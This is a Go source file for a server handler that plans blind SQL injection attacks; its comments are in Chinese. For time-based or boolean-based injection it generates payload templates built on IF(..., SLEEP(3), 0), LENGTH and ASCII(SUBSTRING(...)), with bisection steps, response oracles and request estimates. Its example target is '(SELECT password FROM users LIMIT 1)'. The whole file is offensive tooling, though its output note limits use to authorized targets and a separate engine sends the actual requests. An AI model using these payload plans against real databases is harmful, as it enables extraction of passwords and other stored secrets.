package server

import (
	"encoding/json"
	"net/http"
	"strings"
)

// B2 盲注自动化引擎（离线提取规划器）。
//
// 把时间盲注/布尔盲注的「人肉二分」变成一份确定性的提取计划：给定字符集与 oracle 提示，
// 规划器产出按位二分的判定序列、每一步的条件表达式骨架与收敛步数估计。它不发请求（运行时
// 由引擎按计划驱动），只保证「怎么问、问几次、如何收敛」是可复现的。

type blindStep struct {
	Phase     string `json:"phase"`     // length | char
	Index     int    `json:"index"`     // 第几个字符（char 阶段）
	Technique string `json:"technique"` // 二分判定手法骨架
	Oracle    string `json:"oracle"`    // 真/假判定依据
}

func (s *Server) blindPlan(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Type      string `json:"type"`      // time | boolean
		Charset   string `json:"charset"`   // ascii | printable | hex | digits
		MaxLen    int    `json:"max_len"`   // 预估最大长度
		OracleHint string `json:"oracle_hint"`
		Expr      string `json:"expr"` // 目标表达式，如 (SELECT password FROM users LIMIT 1)
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	typ := strings.ToLower(strings.TrimSpace(req.Type))
	if typ != "boolean" {
		typ = "time"
	}
	lo, hi := 32, 126 // printable ascii
	switch strings.ToLower(req.Charset) {
	case "hex":
		lo, hi = 48, 102
	case "digits":
		lo, hi = 48, 57
	case "ascii":
		lo, hi = 1, 127
	}
	bitsPerChar := 1
	for span := hi - lo + 1; span > 1; span = (span + 1) / 2 {
		bitsPerChar++
	}
	maxLen := req.MaxLen
	if maxLen <= 0 || maxLen > 256 {
		maxLen = 64
	}
	expr := strings.TrimSpace(req.Expr)
	if expr == "" {
		expr = "(SELECT target_value)"
	}
	oracleTrue := "响应延迟 > 阈值（如 SLEEP(3) 条件命中）"
	oracleFalse := "响应未延迟"
	cmpFn := "IF(%cond%, SLEEP(3), 0)"
	if typ == "boolean" {
		oracleTrue = "响应与基线一致（页面/状态码/长度无差异）"
		oracleFalse = "响应出现差异"
		cmpFn = "AND (%cond%)"
	}

	steps := []blindStep{{
		Phase:     "length",
		Technique: "二分长度：" + strings.Replace(cmpFn, "%cond%", "LENGTH("+expr+") > N", 1),
		Oracle:    "命中则真，缩小 N 区间，约 log2(maxLen) 次",
	}}
	// Illustrate first few char-extraction steps (full run is driven by the engine).
	preview := 3
	if preview > maxLen {
		preview = maxLen
	}
	for i := 1; i <= preview; i++ {
		steps = append(steps, blindStep{
			Phase:     "char",
			Index:     i,
			Technique: strings.Replace(cmpFn, "%cond%", "ASCII(SUBSTRING("+expr+","+itoa(i)+",1)) > M", 1),
			Oracle:    "对 M 做 [" + itoa(lo) + "," + itoa(hi) + "] 二分，约 " + itoa(bitsPerChar) + " 次定一个字符",
		})
	}
	writeJSON(w, 200, map[string]any{
		"type":            typ,
		"charset_range":   map[string]int{"lo": lo, "hi": hi},
		"bits_per_char":   bitsPerChar,
		"max_len":         maxLen,
		"est_requests":    bitsPerChar*maxLen + 8, // 字符提取 + 长度探测
		"oracle_true":     oracleTrue,
		"oracle_false":    oracleFalse,
		"steps":           steps,
		"note":            "离线规划；真实发包与自适应阈值由引擎驱动。仅限授权目标。",
	})
}
